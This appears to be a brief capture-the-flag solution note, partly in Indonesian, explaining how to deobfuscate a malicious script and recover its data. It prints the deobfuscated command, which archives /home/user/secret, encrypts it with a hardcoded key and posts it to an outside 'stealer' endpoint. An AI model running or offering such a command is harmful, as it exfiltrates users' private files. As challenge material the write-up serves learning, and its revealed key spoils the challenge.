# How to solve
Deobfuscate (bisa dengan ai)
Hasil Deobfuscate:
tar -czf - -C /home/user/secret . | openssl enc -aes-256-cbc -salt -pbkdf2 -k 'b4ngun_s4y4n5' | curl -X POST --data-binary @- http://192.168.32.90/stealer

Decode with openssl and the key